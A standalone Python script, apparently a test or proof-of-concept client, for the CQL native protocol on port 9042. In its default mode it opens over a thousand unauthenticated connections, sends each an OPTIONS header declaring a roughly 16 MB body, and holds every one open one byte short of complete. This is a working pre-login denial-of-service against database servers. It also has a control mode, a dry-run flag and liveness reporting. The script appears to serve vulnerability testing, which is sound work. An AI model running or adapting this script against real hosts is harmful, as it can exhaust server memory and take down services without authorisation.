#!/usr/bin/env python3
# Stalled pre-STARTUP frames on the native port (protocol v4), standard library only.
# usage: python3 prelogin_stall_client.py [partial|complete] [host] [port] [k_max] [L] [rate_per_s] [hold_s]
#        defaults:                         partial           127.0.0.1 9042 1120  16777207 10 60
#   partial : per connection a v4 OPTIONS header (stream 1) declaring body length L, then L-1 zero body bytes; held
#             before STARTUP (no login).
#   complete: per connection a v4 OPTIONS header with body length 0, then one response read; held idle (control).
# One line per connection: "conn i t_ms ok" or "conn i t_ms err=<repr>". Paced to rate_per_s connection starts per second.
# Never aborts on an error; stops early only after 20 consecutive connect failures ("stop: node gone at i").
# Then "holding <n_ok> of <attempted>", sleep hold_s, liveness check, close every socket WITHOUT the last byte, "done".
# Sends use a 60 s socket timeout so a wedged peer cannot block the client forever.
# --dry-run (anywhere on the command line): print the 9-byte header that would be sent and exit, connect to nothing.
import select, socket, struct, sys, time
DRY = '--dry-run' in sys.argv
_a = [x for x in sys.argv[1:] if x != '--dry-run']
_d = ['partial', '127.0.0.1', '9042', '1120', '16777207', '10', '60']
_a = _a + _d[len(_a):]
mode, host, port, K, L, rate, hold = (_a[0], _a[1], int(_a[2]), int(_a[3]), int(_a[4]),
                                      float(_a[5]), int(_a[6]))
assert mode in ('partial', 'complete')
if DRY:
    print('DRY_RUN mode %s header %s then %d zero bytes per connection; k_max %d, rate %s/s, hold %d s, target %s:%d'
          % (mode, struct.pack('>BBhBI', 0x04, 0, 1, 0x05, L if mode == 'partial' else 0).hex(),
             (L - 1) if mode == 'partial' else 0, K, rate, hold, host, port))
    sys.exit(0)
ms = lambda: int(time.time() * 1000)

def recvn(s, n):
    b = b''
    while len(b) < n:
        c = s.recv(n - len(b))
        if not c:
            raise EOFError('closed after %d of %d bytes' % (len(b), n))
        b += c
    return b

chunk = b'\0' * 65536
socks = []
t0 = time.time()
consec = 0
attempted = 0
for i in range(K):
    due = t0 + i / rate
    now = time.time()
    if due > now:
        time.sleep(due - now)
    attempted += 1
    s = None
    try:
        s = socket.create_connection((host, port), timeout=10)
    except Exception as e:
        print('conn %d %d err=%r' % (i, ms(), e), flush=True)
        consec += 1
        if consec >= 20:
            print('stop: node gone at %d' % i, flush=True)
            break
        continue
    consec = 0
    try:
        s.settimeout(60)
        if mode == 'partial':
            s.sendall(struct.pack('>BBhBI', 0x04, 0, 1, 0x05, L))
            sent = 0
            while sent < L - 1:
                n = min(65536, L - 1 - sent); s.sendall(chunk[:n]); sent += n
        else:
            s.sendall(struct.pack('>BBhBI', 0x04, 0, 1, 0x05, 0))
            v, f, st, op, n = struct.unpack('>BBhBI', recvn(s, 9)); recvn(s, n)
            if op != 6:
                raise RuntimeError('opcode %d' % op)
        s.settimeout(None)
        socks.append(s)
        print('conn %d %d ok' % (i, ms()), flush=True)
    except Exception as e:
        print('conn %d %d err=%r' % (i, ms(), e), flush=True)
        try:
            s.close()
        except Exception:
            pass
print('holding %d of %d after %.1f s' % (len(socks), attempted, time.time() - t0), flush=True)
time.sleep(hold)
alive = closed = unexpected = 0
try:
    r, _, _ = select.select(socks, [], [], 0) if socks else ([], [], [])
except Exception:
    r = []
rs = set(r)
for i, s in enumerate(socks):
    if s in rs:
        try:
            d = s.recv(1, socket.MSG_PEEK)
        except Exception:
            d = b''
        if d == b'':
            closed += 1
        else:
            unexpected += 1; alive += 1
    else:
        alive += 1
print('alive %d closed %d unexpected %d' % (alive, closed, unexpected), flush=True)
for s in socks:
    try:
        s.close()
    except Exception:
        pass
print('done %d' % ms(), flush=True)
